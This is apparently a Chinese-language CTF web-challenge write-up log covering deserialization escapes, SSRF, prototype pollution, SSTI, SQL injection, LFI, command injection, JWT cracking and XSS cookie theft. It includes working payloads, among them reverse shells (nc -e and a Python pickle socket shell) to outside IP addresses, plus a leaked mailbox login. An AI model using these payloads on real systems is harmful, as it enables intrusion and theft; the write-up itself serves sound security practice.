    public $username;
    public $password;

    public function __construct($username, $password){
        $this->username = $username;
        $this->password = $password;
    }

}

function write($data){
    global $tmp;
    $data = str_replace(chr(0).'*'.chr(0), '\0\0\0', $data);
    $tmp = $data;
}

function read(){
    global $tmp;
    $data = $tmp;
    $r = str_replace('\0\0\0', chr(0).'*'.chr(0), $data);
    return $r;
}

$tmp = "test";
$username = $_POST['username'];
$password = $_POST['password'];

$a = serialize(new User($username, $password));
if(preg_match('/flag/is',$a))
    die("NoNoNo!");

unserialize(read(write($a)));
```

还是学了一下，这里的反序列化点是User类，自动反序列化。跟看文件的evil类没有关联。

可控点是username和password，所以我们自然而然想到，把序列化后的字符串当用户名或者密码传入。直接传入被当成字符串的，没有效果。

先看看处理流程，他把User对象前后用了write和read函数。这个write函数是幌子，没有返回值。有用的是read，它把参数中的`\0\0\0`替换成三个字符。例如我username输入，`\0\0\0`，经过read变成三个字符。这样反序列化就会往后再读取三个字符，直到6个。

evil类读取hint.php的序列化对象是：

```php
O:4:"evil":1:{s:4:"hint";s:8:"hint.php";}
```

把这个字符串当password输入，查看User类序列化：

```php
O:4:"User":2:{s:8:"username";s:5:"admin";s:8:"password";s:41:"O:4:"evil":1:{s:4:"hint";s:8:"hint.php";}";}
```

我们的目的就是让password里面塞入的evil序列化字符串成为真正的对象。

这里用到逃逸，把`";s:5:"admin";s:8:"password";s:41:"`变成username，后面的O开头的自然就是内嵌对象。这个字符串长度是23，我们每次替换只能逃逸三个长度，所以只能逃逸3的倍数。所以这里使它逃逸24个长度，手动在末尾补个字符就行。

username填入8组`\0\0\0`：

```php
O:4:"User":2:{s:8:"username";s:48:"********";s:8:"password";s:41:"O:4:"evil":1:{s:4:"hint";s:8:"hint.php";}";}
```

手动补个填充用的字符`k`，并且补充闭合符号：`";`，这样才能让语法结构完整：

```php
O:4:"User":2:{s:8:"username";s:48:"********";s:8:"password";s:41:"k";O:4:"evil":1:{s:4:"hint";s:8:"hint.php";}";}
```

由于evil类有`__wakeup`，这里把evil对象数量+1：

```php
O:4:"User":2:{s:8:"username";s:48:"********";s:8:"password";s:41:"k";O:4:"evil":2:{s:4:"hint";s:8:"hint.php";}";}
```

现在往靶机POST数据：

```php
username=\0\0\0\0\0\0\0\0\0\0\0\0\0\0\0\0\0\0\0\0\0\0\0\0&password=k";O:4:"evil":2:{s:4:"hint";s:8:"hint.php";}
```

得到hint：

```php
<?php
 $hint = "index.cgi";
 // You can't see me~
```

内容是：

```json
{ "args": { "name": "Bob" }, "headers": { "Accept": "*/*", "Host": "httpbin.org", "User-Agent": "curl/7.64.0", "X-Amzn-Trace-Id": "Root=1-694ded5b-418e6aeb2239bd6e336ba78e" }, "origin": "171.80.2.169", "url": "http://httpbin.org/get?name=Bob" }
```

我刚开始没看出来，然后理解了

这是个服务器的响应头，收到参数Bob，然后就生成url，发起请求。想到SSRF

这里改成其他参数，可以看到url也变了，这里使用伪协议读取一下：

```http
/index.cgi?name=file:///etc/passwd
```

没有变化，是被过滤了，wp说file前面加空格就行，离谱。你们怎么那么天才

后记：这个绕过在以前刷的题我就写过。。。[BUUCTF Web 刷题记录-[RoarCTF 2019]Easy Calc ↗](http://localhost:1313/post/e006e9/#roarctf-2019easy-calc)

老是刷过还忘了

```
/index.cgi?name= file:///etc/passwd
```

这杨就看到了，直接猜文件在根目录：

```
/index.cgi?name= file:///flag
```

## sodirty

扫到备份www.zip

看源码，我以为是简单操作，首先新建用户，通过update修改名字，密码，年龄，符合条件后访问getflag就行

```javascript
const Admin = {
    "password":process.env.password?process.env.password:"password"
}

router.post("/getflag", function (req, res, next) {
    if (req.body.password === undefined || req.body.password === req.session.challenger.password){
        res.send("登录失败");
    }else{
        if(req.session.challenger.age > 79){
            res.send("糟老头子坏滴很");
        }
        let key = req.body.key.toString();
        let password = req.body.password.toString();
        if(Admin[key] === password){
            res.send(process.env.flag ? process.env.flag : "flag{test}");
        }else {
            res.send("密码错误，请使用管理员用户名登录.");
        }
    }

});
```

但是这里要求Admin常量key键对应的值要为请求体传入的password，Admin就一个键，默认是env里面的。这里蒙不中的。

知识点是原型链污染

update：

```json
{
	"attrkey":"__proto__.newpsw",
	"attrval":"111222"
}
```

就是我在update里面修改原型的值，然后getflag：

```json
{
	"key":"newpsw",
	"password":"111222"
}
```

Admin中没有这个键，它就会向原链找，最终找到我们修改的那个，然后登录成功。

知识点请看：[狼组知识库 - nodejs原型链污染 ↗](https://wiki.wgpsec.org/knowledge/ctf/js-prototype-chain-pollution.html)

## Java EL表达式注入

知识点参考：[Drunkbaby - Java 之 EL 表达式注入 ↗](https://drun1baby.top/2022/09/23/Java-%E4%B9%8B-EL-%E8%A1%A8%E8%BE%BE%E5%BC%8F%E6%B3%A8%E5%85%A5/)

writeup：[ailx10 - Bugku-CTF-Java EL表达式注入 ↗](https://zhuanlan.zhihu.com/p/8675980784)

在那个输入IP的地方填写：

```java
''.getClass().forName('java.lang.Run'+'time').getMethod('exec',''.getClass()).invoke(''.getClass().forName('java.lang.Run'+'time').getMethod('getRu'+'ntime').invoke(null),'nc 111.231.104.121 12138 -e /bin/sh'))
```

反弹shell的格式就是题目提示的。

以后细学，这些貌似在特招里不常见

## 社工-初步收集

有后台，下载辅助软件，逆向或者抓包都能得到邮箱账号和一个授权码：

```
bugkuku@163.com
XSLROCPMNWWZQDZL
```

这个实际上是能登录邮箱的，但是被前人删除了授权码，听说还有删关键信息邮件的，官方有补档，但是没办法每次监控邮箱授权码有没有被篡改。

我登不上，看其他wp知道密码是：mara / 20010206，正经做是登录邮箱后翻邮件找到记录关键信息的，然后按生日生成密码，进行爆破。

登录上之后，在设置里能翻到flag

---

第四页

## ez_java_serialize

Java题，留着吧

## 聪明的php

随便传个参就显示源码：

```php
include('./libs/Smarty.class.php');
echo "pass a parameter and maybe the flag file's filename is random :>";
$smarty = new Smarty();
if($_GET){
    highlight_file('index.php');
    foreach ($_GET AS $key => $value)
    {
        print $key."\n";
        if(preg_match("/flag|\/flag/i", $value)){

            $smarty->display('./template.html');

        }elseif(preg_match("/system|readfile|gz|exec|eval|cat|assert|file|fgets/i", $value)){

            $smarty->display('./template.html');

        }else{
            $smarty->display("eval:".$value);
        }

    }
}
?>
```

`foreach ($_GET AS $key => $value)`意思是get传进去的参数组成KV结构，迭代每个key

看了评论才知道Smarty的模板注入，注入点在最后一个`$value`。他的display方法会造成模板注入，格式是`{php函数}`

由于提示了flag名是随机的，所以需要查目录，评论用的函数是passthru

> passthru是PHP语言中一个常用的系统调用函数，其能够执行系统命令并将结果直接输出到浏览器，也就是说，它的输出是直接传送到输出流而不是通过函数的返回值实现。
>
> ```php
> $command = "ls -al";
> passthru($command);
> ```
>
> 上面的代码通过passthru函数执行了linux系统的ls命令，将结果直接输出在浏览器中。

传入`{passthru("ls /")}`可查看目录，使用`{passthru("tac /_31545")}`即可

第二种是：`{var_dump(scandir("/"))}`查看目录，`{show_source("/_31545")}`来读文件

## Python Pickle Unserializer

知识点看好兄弟的：[dr0n - python反序列化 ↗](https://dr0n1.github.io/posts/ab2b72a2/)

扫描到source路径有源码：

```python
#!/usr/bin/python3
# -*- coding: UTF-8 -*-
"""
@ Author: HeliantHuS
@ Codes are far away from bugs with the animal protecting
@ Time: 2021-08-05
@ FileName: main.py
"""
import pickle
import base64
from flask import Flask, request
app = Flask(__name__)
@app.route("/", methods=["GET"])
def index():
    return """
Not Found
The requested URL was not found on the server. If you entered the URL manually please check your spelling and try again.

""", 666, [("TIPS", "/source")]

@app.route("/source", methods=["GET"])
def source():
    with open(__file__, "r") as fp:
        return fp.read()
@app.route("/flag", methods=["PUT"])
def get_flag():
    try:
        data = request.json
        if data:
            return pickle.loads(base64.b64decode(data["payload"]))
        return "MISSED"
    except:
        return "OH NO!!!"
if __name__ == '__main__':
    app.run(host="0.0.0.0", port=80)
```

不太明白怎么不输出，能return missed，为什么上一个return不能返回我的whoami呢？

我传入了json，为啥还missed

这里看的wp：

- [三希堂法帖 ↗](https://blog.csdn.net/prosche_1107/article/details/126840631?fromshare=blogdetail&sharetype=blogdetail&sharerId=126840631&sharerefer=PC&sharesource=qq_45619909&sharefrom=from_link)
- [Cyberbolt ↗](https://github.com/Cyberbolt/-WriteUp-Python-Pickle-Unserializer/blob/main/test.py)
- [ailx10 ↗](https://zhuanlan.zhihu.com/p/8676478674)

使用生成payload的脚本：

```python
import pickle
import base64
import subprocess

class Exploit:
    def __reduce__(self):
        # 返回一个可调用对象和其参数
        return (subprocess.call, (["python3","-c",'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("144.34.162.13",6666));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call(["/bin/sh","-i"]);'],))

# 创建 payload
exploit = Exploit()
payload = base64.b64encode(pickle.dumps(exploit)).decode()
print(payload)
```

然后BP发包就行，源码里指定请求方式用PUT，put和post格式一样的，注意mime改一下application/json

这题以后细看吧，先放着

## Java Fastjson Unserialize

先放着

## CaaS1

源码：

```python
#!/usr/bin/env python3
from flask import Flask, request, render_template, render_template_string, redirect
import subprocess
import urllib

app = Flask(__name__)

def blacklist(inp):
    blacklist = ['mro','url','join','attr','dict','()','init','import','os','system','lipsum','current_app','globals','subclasses','|','getitem','popen','read','ls','flag.txt','cycler','[]','0','1','2','3','4','5','6','7','8','9','=','+',':','update','config','self','class','%','#']
    for b in blacklist:
        if b in inp:
            return "Blacklisted word!"
    if len(inp) <= 70:
        return inp
    if len(inp) > 70:
        return "Input too long!"

@app.route('/')
def main():
    return redirect('/generate')

@app.route('/generate',methods=['GET','POST'])
def generate_certificate():
    if request.method == 'GET':
        return render_template('generate_certificate.html')
    elif request.method == 'POST':
        name = blacklist(request.values['name'])
        teamname = request.values['team_name']
        return render_template_string(f'<p>Haha! No certificate for {name}</p>')

if __name__ == '__main__':
    app.run(host='0.0.0.0', port=80)
```

模板注入点在{name}

焚靖也不行了

先放着

钱花了，先偷个payload吧：

```python
name={{g.pop["__global""s__"].__builtins__.eval(request.form.team_name)}}&team_name=__import__("os").popen("cat flag.txt").read()
```

## CBC

扫到`.index.php.swp`，使用`vim -r .index.php.swp`恢复文件，然后`:w 1.txt`保存到新文件。

源码：

```php
<!DOCTYPE html PUBLIC "-//W3C//DTD XHTML 1.0 Transitional//EN" "http://www.w3.org/TR/xhtml1/DTD/xhtml1-transitional.dtd">
<html>
<head>
<meta http-equiv="Content-Type" content="text/html; charset=utf-8" />
<title>Login Form</title>
<link href="static/css/style.css" rel="stylesheet" type="text/css" />
<script type="text/javascript" src="static/js/jquery.min.js"></script>
<script type="text/javascript">
$(document).ready(function() {
	$(".username").focus(function() {
		$(".user-icon").css("left","-48px");
	});
	$(".username").blur(function() {
		$(".user-icon").css("left","0px");
	});

	$(".password").focus(function() {
		$(".pass-icon").css("left","-48px");
	});
	$(".password").blur(function() {
		$(".pass-icon").css("left","0px");
	});
});
</script>
</head>

<?php
define("SECRET_KEY", file_get_contents('/root/key'));
define("METHOD", "aes-128-cbc");
session_start();

function get_random_iv(){
    $random_iv='';
    for($i=0;$i<16;$i++){
        $random_iv.=chr(rand(1,255));
    }
    return $random_iv;
}

function login($info){
    $iv = get_random_iv();
    $plain = serialize($info);
    $cipher = openssl_encrypt($plain, METHOD, SECRET_KEY, OPENSSL_RAW_DATA, $iv);
    $_SESSION['username'] = $info['username'];
    setcookie("iv", base64_encode($iv));
    setcookie("cipher", base64_encode($cipher));
}

function check_login(){
    if(isset($_COOKIE['cipher']) && isset($_COOKIE['iv'])){
        $cipher = base64_decode($_COOKIE['cipher']);
        $iv = base64_decode($_COOKIE["iv"]);
        if($plain = openssl_decrypt($cipher, METHOD, SECRET_KEY, OPENSSL_RAW_DATA, $iv)){
            $info = unserialize($plain) or die("<p>base64_decode('".base64_encode($plain)."') can't unserialize</p>");
            $_SESSION['username'] = $info['username'];
        }else{
            die("ERROR!");
        }
    }
}

function show_homepage(){
    if ($_SESSION["username"]==='admin'){
        echo '<p>Hello admin</p>';
        echo '<p>Flag is $flag</p>';
    }else{
        echo '<p>hello '.$_SESSION['username'].'</p>';
        echo '<p>Only admin can see flag</p>';
    }
    echo '<p><a href="loginout.php">Log out</a></p>';
}

if(isset($_POST['username']) && isset($_POST['password'])){
    $username = (string)$_POST['username'];
    $password = (string)$_POST['password'];
    if($username === 'admin'){
        exit('<p>admin are not allowed to login</p>');
    }else{
        $info = array('username'=>$username,'password'=>$password);
        login($info);
        show_homepage();
    }
}else{
    if(isset($_SESSION["username"])){
        check_login();
        show_homepage();
    }else{
        echo '<body class="login-body">
                <div id="wrapper">
                    <div class="user-icon"></div>
                    <div class="pass-icon"></div>
                    <form name="login-form" class="login-form" action="" method="post">
                        <div class="header">
                        <h1>Login Form</h1>
                        <span>Fill out the form below to login to my super awesome imaginary control panel.</span>
                        </div>
                        <div class="content">
                        <input name="username" type="text" class="input username" value="Username" onfocus="this.value=\'\'" />
                        <input name="password" type="password" class="input password" value="Password" onfocus="this.value=\'\'" />
                        </div>
                        <div class="footer">
                        <input type="submit" name="submit" value="Login" class="button" />
                        </div>
                    </form>
                </div>
            </body>';
    }
}
?>
</html>
```

有点难，CBC没想到可以这样攻击，放个wp，以后再来做：[Allard_ - Bugku Login4 (CBC字节翻转攻击) ↗](https://blog.csdn.net/u013577244/article/details/86310881?utm_medium=distribute.pc_relevant.none-task-blog-BlogCommendFromBaidu-3.not_use_machine_learn_pai&depth_1-utm_source=distribute.pc_relevant.no)

先放着

## noteasytrick

提示说 fastcoll 内置类反序列化

完全没听说过的东西，先放着

## 简单的Include

伪协议读取index.php，源码：

```php
if (isset($page)) {
    // WAF 1: 禁止目录遍历
    if (strpos($page, "..") !== false) {
        die("<div class='notice'>Hacker deteced! [No Traversal]</div>");
    }

    // WAF 2: 禁止直接读取flag
    if (strpos($page, "flag") !== false) {
        die("<div class='notice'>Hacker deteced! [No Flag]</div>");
    }

    // 漏洞点
    include($page);

}
```

这里include了，php伪协议是读网站文件的。PHP 将 Data URL 内容当作 PHP 代码处理，直接用data伪协议执行命令

查目录和输出flag

```php
<?php system("ls /")?>
<?php system("cat /fla?")?>
```

这里也能用scandir，var_dump，print_r等输出。

也能用短标签`<?=`，相当于`<?php echo`，这里短一点就：`<?=exec("cat /fla?")?>`

对了，system函数是直接执行系统命令，系统的任何回显都会被打印出来，这个函数在命令执行完返回的是命令退出状态。

而exec和shell_exec是返回命令结果，需要使用var_dump，print_r，echo等函数打印出来。

## msg_board

先放着

好长好难，我用AI做不出来，AI说的我改造一下发留言了，伪装我写出来了

放个源码，以后再搞吧

```php
<?php
session_start();

class User {
    private $conn;

    public $id;
    public $username;
    public $password;

    public function __construct($id = null, $un="ctfer", $pwd="123" ) {
        $this->conn = new PDO_connect();
        if ($id) {
            $this->id = $id;
            $this->username = $un;
            $this->password = $pwd;
        }
    }

    public function log() {
        try {
            $sql = "SELECT * FROM users WHERE username = :username";
            $pdo = $this->conn->get_connection();
            $stmt = $pdo->prepare($sql);

            $stmt->bindParam(':username', $this->username);
            $stmt->execute();
            $result = $stmt->fetch();
            return $result;
        } catch (PDOException $e) {
            echo $e->getMessage();
        }
    }

    public function __destruct() {
        if ($this->username) {
            $results = $this->log();
            $log_mess = serialize($results);

            file_put_contents("log/" . md5($this->username) . ".txt", $log_mess . " at " . time() ."\n", FILE_APPEND);
        }
    }
}

class UserMessage {
    private $filePath;

    public function __construct() {
        $this->filePath = "upload/ctfer_message.txt";
    }

    public function getFilePath() {
        return $this->filePath;
    }

    public function writeMessage($message) {
        $result = file_put_contents($this->filePath, $message);
        return $result !== false;
    }

    public function deleteMessage($path) {
        $path = $path . ".txt";
        if (file_exists($path)) {
            $result = unlink($path);
            return $result !== false;
        }
        return false;
    }

    public function __set($name, $value) {
        $this->$name = $value;
        if ($this->filePath && file_exists($this->filePath)) {
            $logContent = file_get_contents($this->filePath) . "</br>";
            file_put_contents("/var/www/html/log/" . md5($this->filePath) . ".txt", $logContent);
        }
    }
}

class PDO_connect {
    private $pdo;
    public $con_options = [];
    public $smt;
    public $conn = null;

    public function __construct() {
        $this->con_options = array(
            "dsn" => "sqlite:db.db",
            'user' => 'ctf',
            'password' => '123456',
            'charset' => 'utf8',
            'options' => array(
                PDO::ATTR_DEFAULT_FETCH_MODE => PDO::FETCH_ASSOC,
                PDO::ATTR_ERRMODE => PDO::ERRMODE_EXCEPTION
            )
        );
    }

    public function get_connection() {
        try {
            $this->conn = new PDO(
                $this->con_options['dsn'],
                $this->con_options['user'],
                $this->con_options['password']
            );

            if ($this->con_options['options'][PDO::ATTR_ERRMODE]) {
                $this->conn->setAttribute(PDO::ATTR_ERRMODE, $this->con_options['options'][PDO::ATTR_ERRMODE]);
            }

            if (isset($this->con_options['options'][PDO::ATTR_DEFAULT_FETCH_MODE])) {
                $this->conn->setAttribute(
                    PDO::ATTR_DEFAULT_FETCH_MODE,
                    $this->con_options['options'][PDO::ATTR_DEFAULT_FETCH_MODE]
                );
            }

        } catch (PDOException $e) {
            echo 'Connection Error: ' . $e->getMessage();
        }
        return $this->conn;
    }
}

$user = new User(1, "ctfer");
$userMessage = new UserMessage($user->username);

$action = $_GET['action'] ?? '';

switch ($action) {
    case 'write':
        if ($_SERVER['REQUEST_METHOD'] === 'POST') {
            $message = base64_decode($_POST['message']) ?? '';
            if ($userMessage->writeMessage($message)) {
                echo "留言已保存！";
                $_SESSION['message_path'] = $userMessage->getFilePath();
            } else {
                echo "保存失败";
            }
        }
        break;

    case 'view':
        $path = $userMessage->getFilePath();
        if (file_exists($path)) {
            echo "留言内容：<br>";
            echo htmlspecialchars(file_get_contents($path));
        } else {
            echo "暂无留言";
        }
        break;

    case 'delete':
        $message = $_POST['message_path'] ? $_POST['message_path'] : $_SESSION['message_path'];
        $msg = $userMessage->deleteMessage($message);
        if ($msg) {
            echo "留言已成功删除";
        } else {
            echo "操作失败，请重新尝试";
        }
        break;

    default:
        highlight_file(__FILE__);
}

?>
```

平台Web刷完了

---

比赛真题

## inspect-me

Ctrl + U

## my-first-sqli

```sql
1'or 1=1--+
```

万能密码

## post-the-get

F12 改一下表单的GET为POST，删除input的disabled

内容随便写

## sqli-0x1

略难，主要代码有的没看懂，而且不知道%09绕过。但是我知道用union select造假数据

F12提示：/pls_help

源码：注释是我写的

```php
<?php
error_reporting(0);
error_log(0);

require_once("flag.php");
// waf
function is_trying_to_hak_me($str)
{
    $blacklist = ["' ", " '", '"', "`", " `", "` ", ">", "<"];
    // 若含单引号
    if (strpos($str, "'") !== false) {
        //若 非 字母'字母 结构
        if (!preg_match("/[0-9a-zA-Z]'[0-9a-zA-Z]/", $str)) {
            return true;
        }
    }
    //遍历黑名单，存在就true
    foreach ($blacklist as $token) {
        if (strpos($str, $token) !== false) return true;
    }
    return false;
}

if (isset($_GET["pls_help"])) {
    highlight_file(__FILE__);
    exit;
}

if (isset($_POST["user"]) && isset($_POST["pass"]) && (!empty($_POST["user"])) && (!empty($_POST["pass"]))) {
    $user = $_POST["user"];
    $pass = $_POST["pass"];
    //只对user过滤
    if (is_trying_to_hak_me($user)) {
        die("why u bully me");
    }

    $db = new SQLite3("/var/db.sqlite");
    $result = $db->query("SELECT * FROM users WHERE username='$user'");
    //语法出错就die
    if ($result === false) die("pls dont break me");
    //从sql语句里面匹配数据
    else $result = $result->fetchArray();

    if ($result) {
        //用$把password分为两部分
        $split = explode('$', $result["password"]);
        // 前一部分是hash值
        $password_hash = $split[0];
        // 后面是盐
        $salt = $split[1];
        //若 输入的密码拼接盐，sha256之后等于输入的密码前半部分，就登录成功
        if ($password_hash === hash("sha256", $pass.$salt)) $logged_in = true;
        else $err = "Wrong password";
    }
    else $err = "No such user";
}
?>

<!DOCTYPE html>
<html>
<head>
    <title>Hack.INI 9th - SQLi</title>
</head>
<body>
    <?php if (isset($logged_in) && $logged_in): ?>
    <p>Welcome back admin! Have a flag: <?=htmlspecialchars($flag);?><p>
    <?php else: ?>
    <form method="post">
        <input type="text" placeholder="Username" name="user" required>
        <input type="password" placeholder="Password" name="pass" required>
        <button type="submit">Login</button>
        <br><br>
        <?php if (isset($err)) echo $err; ?>
    </form>
    <?php endif; ?>
    <!-- <a href="/?pls_help">get some help</a> -->
</body>
</html>
```

过滤那里，只过滤user，并且user可以有单引号，但是必须是被字母数字夹住。例如`a'or`这种

这里先执行

```sql
pass=123456&user=admin'order by 2;
```

写3报错，说明只有俩字段，根据后面那个fetcharray，我猜测就是username和password

这里随便构造密码和盐，我设置的密码是pass，盐是cc

passcc的sha256是：

```
2118ddac2ec2e1f9c1ead1fb8e32ad75169ea98579631d9d70cbb4ff07f8d934
```

所以构造：

```sql
pass=pass&user=adm'union select 'a','2118ddac2ec2e1f9c1ead1fb8e32ad75169ea98579631d9d70cbb4ff07f8d934$cc';
```

此时就无法通过waf，因为存在空格单引号，这里空格用`%09`绕过：

```sql
pass=pass&user=adm'union%09select%09'a','2118ddac2ec2e1f9c1ead1fb8e32ad75169ea98579631d9d70cbb4ff07f8d934$cc';
```

这里也可以用%0a绕过，参考：

[URL编码绕过（Web场景） ↗](https://wilesangh.github.io/ctf-web/bash%E7%A9%BA%E6%A0%BC%E7%BB%95%E8%BF%87%E6%8A%80%E5%B7%A7/#3-urlweb)

## baby lfi

英语，说支持两个语言，让传入language parameter，还提示了passwd

这里写：

```ini
/?language=/etc/passwd
```

## baby lfi 2

需要点脑洞，就提示了languages目录，居然要写：

```
./languages/../../../../../../etc/passwd
```

## challenge-creator

难，原型链污染加CSP，先放着

## HEADache

太垃圾了这题，请求头里面写：

```yaml
Wanna-Something: can-i-have-a-flag-please
```

至于为什么，猜的

## lfi

`../`置空，双写绕过

```ini
/?language=....//....//....//....//....//etc/passwd
```

## nextGen 1

有个JS，研究半天：

```js
function myFunc(eventObj) {
    var xhttp = new XMLHttpRequest();
    xhttp.onreadystatechange = function () {
      if (this.readyState == 4 && this.status == 200) {
        document.getElementById("content").innerHTML = xhttp.responseText;
      }
    };
    xhttp.open("POST", '/request');
    xhttp.setRequestHeader("Content-Type", "application/x-www-form-urlencoded");
    xhttp.send("service=" + this.attributes.link.value);

  }

  var dep = document.getElementsByClassName('department');
  for (var i = 0; i < dep.length; i++) {
    dep[i].addEventListener('click', myFunc);
  }
```

就是那个下拉菜单，点击每一个都会调用myFunc，函数内容说什么没看懂，但是看到if结束后，有个发起post 的请求，那个send应该是post的body内容。所以在bp里面一直写service，但一直报服务器内部错误：`Internal Server Error`

所以猜测是SSRF打内网，这里用data协议：

```ini
service=data://text/plain;127.0.0.1
```

回显127.0.0.1，立马使用file协议，果然出来了：

```ini
service=file:///flag.txt
```

根据那个js，别忘了post的路径是`/request`

## nextGen 2

相比上一题必须用IP访问了，并且禁用了127.0.0.1

这里可以用各种变体：

```bash
service=file://127.0.00.1/flag.txt
service=file://127.0.0.01/flag.txt
service=file://127.1/flag.txt
service=file://0177.1/flag.txt # 八进制
service=file://0x7f.1/flag.txt # 十六进制，注意这里不能大写
service=file://2130706433/flag.txt # 十进制整数形式
```

## Whois

不会，看了wp发现很简单，query.php不带任何参数，居然显示源码：

```php
<?php

error_reporting(0);

$output = null;
$host_regex = "/^[0-9a-zA-Z][0-9a-zA-Z\.-]+$/";
$query_regex = "/^[0-9a-zA-Z\. ]+$/";

if (isset($_GET['query']) && isset($_GET['host']) &&
      is_string($_GET['query']) && is_string($_GET['host'])) {

  $query = $_GET['query'];
  $host = $_GET['host'];

  if ( !preg_match($host_regex, $host) || !preg_match($query_regex, $query) ) {
    $output = "Invalid query or whois host";
  } else {
    $output = shell_exec("/usr/bin/whois -h ${host} ${query}");
  }

}
else {
  highlight_file(__FILE__);
  exit;
}

?>

<!DOCTYPE html>
<html>
  <head>
    <title>Whois</title>
  </head>
  <body>
    <pre><?= htmlspecialchars($output) ?></pre>
  </body>
</html>
```

就是要求都要字母数字组成，前面那个带点，无所谓。主要是他后面会拼接命令。

这里用`%09`（Tab制表符）不行，并没有让命令隔开，可以用`0a`（换行符），后面直接跟ls

```bash
/query.php?host=whois.verisign-grs.com%0a&query=ls
```

因为是直接执行命令，后面不用带分号之类的

然后有个flag，直接cat读取：

```bash
/query.php?host=whois.verisign-grs.com%0a&query=cat thisistheflagwithrandomstuffthatyouwontguessJUSTCATME
```

**这里能匹配成功是因为php的正则引擎，那个`$`符号不仅能匹配字符串末尾，还能匹配换行符。所以前面都符号，然后匹配到换行符结束。**

所以，下面这种就不符合正则了：

```bash
/query.php?host=whois.verisign-grs.com%0acat&query=thisistheflagwithrandomstuffthatyouwontguessJUSTCATME
```

## adversal

先放着

## filter-madness

源码里有info.php，打开是phpinfo，搜索flag就有

感觉是考察绕过啊，但是嫌太难给了flag？

## charlottesweb

源码提示，打开是个flask源码，然后put方法访问：/super-secret-route-nobody-will-guess就行

## zombie-101

试半天，以为是SSRF，看到提示：admin bot has visited your url还没反应过来

原来是XSS盗Cookie

在XSS.report网站，复制个payload进去，然后放第一个框提交，之后会跳转页面，把新页面的地址复制一下放第二个框，bot会去访问他，此时就偷到cookie了

回xss.report看flag

对于如何偷的，是这个网站自己的脚本

## zombie-201-401

以后再研究

wp：https://web.archive.org/web/20230601090708/https://www.bugsbunnies.tk/2023/03/18/zombie.html

[https://ctf.bugku.com/writeup/detail/id/1413.html ↗](https://ctf.bugku.com/writeup/detail/id/1413.html)

## just-work-type

想到了jwt，没想到jwt爆破密钥

这里用的工具是[jwt-tool ↗](https://github.com/ticarpi/jwt_tool)

-C 指定爆破，-d指定字典：

```bash
py jwt_tool.py eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOnsiYWRtaW4iOmZhbHNlLCJkYXRhIjp7InVzZXJuYW1lIjoiem9tYm8iLCJwYXNzd29yZCI6InpvbWJvIn19LCJpYXQiOjE3Njg0OTQ0NDcsImV4cCI6MTc2ODQ5ODA0N30.feEZbBp__ZCJYG1XoDrhckfs474qVHx-yZl3Gmw4MqM -d "D:\Tools\字典\SecDictionary\用户名o密码字典\TOP密码-增肥全量字典.txt" -C

        \   \        \         \          \                    \
   \__   |   |  \     |\__    __| \__    __|                    |
         |   |   \    |      |          |       \         \     |
         |        \   |      |          |    __  \     __  \    |
  \      |      _     |      |          |   |     |   |     |   |
   |     |     / \    |      |          |   |     |   |     |   |
\        |    /   \   |      |          |\        |\        |   |
 \______/ \__/     \__|   \__|      \__| \______/  \______/ \__|
 Version 2.3.0                \______|             @ticarpi

C:\Users\Tajang/.jwt_tool/jwtconf.ini
Original JWT:

[+] 123 is the CORRECT key!
You can tamper/fuzz the token contents (-T/-I) and sign it using:
python3 jwt_tool.py [options here] -S hs256 -p "123"
```

后面我直接用这个工具改admin为true，-T是交互式修改参数

贴进去，刷新一下就行，刷新不要在F12里面修改完cookie后，再点一下hackbar的execute，因为hackbar自身就带cookie请求的，直接点的话请求头里的header还是旧的。

## easy-pop

没有什么考点

```php
<?php
class lemon{
    protected $ClassObj;
    function __construct()
    {
        $this->ClassObj=new evil();
    }
    function __destruct()
    {
        $this->ClassObj->action();
    }
}
class normal{
    function action(){
        echo "<img src=\"haha.png\" alt=\"\">";
    }
}
class evil{
    private $data;
    function action(){
        show_source("flag.php");
    }
}
$a=new lemon();

print(urlencode(serialize($a)));
```

## checkin

源代码里面，距离上方很大空间，要下滑才能看到
